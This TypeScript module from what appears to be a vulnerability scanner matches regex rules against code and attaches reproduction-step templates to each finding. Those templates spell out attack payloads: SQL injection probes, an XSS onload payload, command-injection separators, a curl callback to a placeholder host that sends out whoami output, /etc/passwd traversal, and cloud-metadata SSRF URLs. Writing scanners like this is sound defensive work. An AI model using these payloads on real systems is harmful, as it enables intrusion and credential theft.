import type { Finding, Language, VulnCategory } from "../types";
import { RULES, Rule } from "./rules";

/** 把字符索引换算为 1-based 行号 */
function indexToLine(content: string, index: number): number {
  let line = 1;
  for (let i = 0; i < index && i < content.length; i++) {
    if (content[i] === "\n") line++;
  }
  return line;
}

/** 取某一行文本（1-based） */
function getLine(lines: string[], line: number): string {
  return lines[line - 1] ?? "";
}

/** 判断 mitigation 是否出现在命中行附近（±2 行） */
function nearbyHasMitigation(lines: string[], line: number, mitigations?: RegExp[]): boolean {
  if (!mitigations || mitigations.length === 0) return false;
  const from = Math.max(1, line - 2);
  const to = Math.min(lines.length, line + 2);
  const ctx = lines.slice(from - 1, to).join("\n");
  return mitigations.some((m) => new RegExp(m.source, m.flags.replace("g", "")).test(ctx));
}

/** 整个文件是否出现任意 amplifier（污点源） */
function fileHasAmplifier(content: string, amplifiers?: RegExp[]): boolean {
  if (!amplifiers || amplifiers.length === 0) return false;
  return amplifiers.some((a) => new RegExp(a.source, a.flags.replace("g", "")).test(content));
}

/** 依据漏洞类别 + 位置生成可复现的攻击步骤模板 */
function buildReproduction(
  category: VulnCategory,
  loc: { file?: string; line?: number; endpoint?: string },
  evidence: string
): string[] {
  const where = loc.endpoint
    ? `目标接口 ${loc.endpoint}`
    : `${loc.file ?? "目标文件"}:${loc.line ?? "?"}`;
  switch (category) {
    case "sql_injection":
      return [
        `定位含注入点的参数（${where}）`,
        `提交单引号探测：在参数后追加 ' ，观察是否返回数据库错误或页面异常`,
        `验证布尔盲注：分别提交 ' AND 1=1-- 与 ' AND 1=2-- ，对比响应差异`,
        `使用 UNION/报错注入读取 version()、current_user 等信息确认可控`,
        `（授权测试中）使用 sqlmap -u "<url>" --batch --dbs 自动化验证与取数`,
      ];
    case "xss":
      return [
        `在可控参数处注入探测载荷：<svg/onload=alert(document.domain)>`,
        `访问含该参数的页面（${where}），观察脚本是否被浏览器执行`,
        `若执行成功，替换为窃取 Cookie 的载荷验证会话窃取可行性`,
        `检查响应是否设置了 CSP 与 HttpOnly，评估实际危害`,
      ];
    case "command_injection":
      return [
        `识别拼接进命令的参数（${where}）`,
        `注入分隔符探测：在参数后追加 ; id 或 | whoami 或 \`id\``,
        `观察响应/日志中是否出现命令执行结果（如 uid=...）`,
        `验证带外（OOB）通道：注入 curl http://<your-host>/$(whoami) 观察回连`,
      ];
    case "path_traversal":
      return [
        `定位文件路径参数（${where}）`,
        `提交回溯序列：../../../../etc/passwd（Windows 用 ..\\..\\）`,
        `观察响应是否返回目标文件内容`,
        `尝试 URL 编码绕过：%2e%2e%2f 重复，确认过滤是否可绕过`,
      ];
    case "broken_access_control":
      return [
        `以低权限/普通用户登录，记录正常请求（${where}）`,
        `篡改对象标识（如 id=1001 → id=1002）或移除/替换鉴权凭证重放`,
        `观察是否能访问/修改不属于当前用户的数据`,
        `横向枚举 ID 验证越权范围，评估数据暴露面`,
      ];
    case "ssrf":
      return [
        `定位服务端取用的 URL 参数（${where}）`,
        `替换为内网地址：http://127.0.0.1:<port> 或 http://169.254.169.254/latest/meta-data/`,
        `观察响应或耗时差异，判断内网端口连通性`,
        `若可读云元数据，提取临时凭证评估危害`,
      ];
    case "insecure_deserialization":
      return [
        `确认反序列化入口接收外部数据（${where}）`,
        `构造恶意序列化载荷（如 pickle/ysoserial 生成的 gadget）`,
        `提交载荷触发反序列化，观察是否执行预期命令`,
        `在授权环境中使用回连验证 RCE`,
      ];
    case "open_redirect":
      return [
        `定位跳转参数（${where}）`,
        `将其改为外部地址：?next=https://evil.example.com`,
        `访问链接，观察是否被重定向到外部站点`,
      ];
    case "hardcoded_secret":
      return [
        `在源码 ${where} 处提取硬编码凭证：${evidence.slice(0, 48)}...`,
        `使用该凭证尝试登录/调用对应服务，确认是否仍然有效`,
        `评估该凭证可访问的资源与权限范围`,
      ];
    case "weak_crypto":
      return [
        `确认 ${where} 处算法用于口令/签名等安全场景`,
        `对弱哈希值使用彩虹表/碰撞工具评估可破解性`,
        `评估业务对完整性/机密性的依赖程度`,
      ];
    case "sensitive_data_exposure":
      return [
        `访问 ${where} 触发异常或读取日志`,
        `观察是否暴露堆栈、配置、口令、令牌等敏感信息`,
        `评估暴露信息可被进一步利用的程度`,
      ];
    default:
      return [`定位问题位置（${where}）`, `构造对应载荷进行验证`, `观察响应确认可利用性`];
  }
}

let counter = 0;
function genId(prefix: string): string {
  counter = (counter + 1) % 100000;
  return `${prefix}-${Date.now().toString(36)}-${counter}`;
}

export interface DetectOptions {
  language: Language;
  filename?: string;
}

/** 对一段代码运行规则引擎，返回去重后的漏洞列表 */
export function detectInCode(content: string, opts: DetectOptions): Finding[] {
  const { language, filename } = opts;
  const lines = content.split(/\r?\n/);
  const findings: Finding[] = [];
  // 去重键：category + line
  const seen = new Map<string, Finding>();

  // 已识别具体语言时：仅运行该语言规则 + 语言无关(generic)规则，避免跨语言误标；
  // 语言未知(generic)时：运行全部规则以保证召回率。
  const applicable =
    language === "generic"
      ? RULES
      : RULES.filter((r) => r.languages.includes(language) || r.languages.includes("generic"));

  for (const rule of applicable) {
    const re = new RegExp(rule.pattern.source, rule.pattern.flags.includes("g") ? rule.pattern.flags : rule.pattern.flags + "g");
    let m: RegExpExecArray | null;
    let guard = 0;
    while ((m = re.exec(content)) !== null && guard < 500) {
      guard++;
      if (m.index === re.lastIndex) re.lastIndex++; // 防止空匹配死循环
      const line = indexToLine(content, m.index);
      const snippet = getLine(lines, line).trim();

      // 跳过注释行里的明显误报（简单启发式）
      const isComment = /^\s*(#|\/\/|\*|--)/.test(getLine(lines, line));
      if (isComment && rule.category !== "hardcoded_secret" && rule.category !== "path_traversal") {
        continue;
      }

      // 置信度动态调整
      let confidence = rule.baseConfidence;
      if (fileHasAmplifier(content, rule.amplifiers)) confidence += 10;
      if (nearbyHasMitigation(lines, line, rule.mitigations)) confidence -= 28;
      confidence = Math.max(35, Math.min(99, confidence));

      const key = `${rule.category}:${line}`;
      const existing = seen.get(key);
      if (existing && existing.confidence >= confidence) continue;

      const finding: Finding = {
        id: genId(rule.category.toUpperCase().slice(0, 4)),
        category: rule.category,
        title: rule.title,
        severity: rule.severity,
        exploitability: rule.exploitability,
        confidence,
        cwe: rule.cwe,
        owasp: rule.owasp,
        location: {
          file: filename,
          line,
          snippet: snippet.slice(0, 200),
        },
        description: rule.description,
        exploitConditions: rule.exploitConditions,
        reproduction: buildReproduction(rule.category, { file: filename, line }, m[0]),
        impact: rule.impact,
        remediation: rule.remediation,
        evidence: m[0].slice(0, 160),
      };
      seen.set(key, finding);
    }
  }

  for (const f of seen.values()) findings.push(f);
  // 按严重度 + 置信度排序
  const sevRank: Record<string, number> = { high: 3, medium: 2, low: 1, info: 0 };
  findings.sort(
    (a, b) =>
      sevRank[b.severity] - sevRank[a.severity] ||
      b.confidence - a.confidence ||
      (a.location.line ?? 0) - (b.location.line ?? 0)
  );
  return findings;
}
